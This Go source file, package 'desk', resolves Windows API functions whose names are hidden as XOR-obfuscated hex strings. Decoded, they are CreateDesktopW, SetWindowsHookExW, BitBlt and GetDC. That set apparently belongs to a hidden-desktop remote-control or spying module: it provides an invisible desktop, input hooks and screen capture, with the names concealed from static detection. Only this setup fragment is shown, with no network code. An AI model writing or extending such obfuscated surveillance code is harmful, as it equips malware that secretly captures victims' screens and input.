package desk

import (
	"encoding/hex"
	"syscall"
)

var (
	user32 = syscall.NewLazyDLL("user32.dll")
	gdi32  = syscall.NewLazyDLL("gdi32.dll")

	createDesktopW = user32.NewProc(dq("7445525643527352445c43584760"))
	setWindowsHookExW = user32.NewProc(dq("645243605e59535840447f58585c724f60"))
	bitBlt = gdi32.NewProc(dq("755e43755b43"))
	getDC = user32.NewProc(dq("7052437374"))
)

func dq(s string) string {
	b, _ := hex.DecodeString(s)
	for i := range b {
		b[i] ^= 0x37
	}
	return string(b)
}
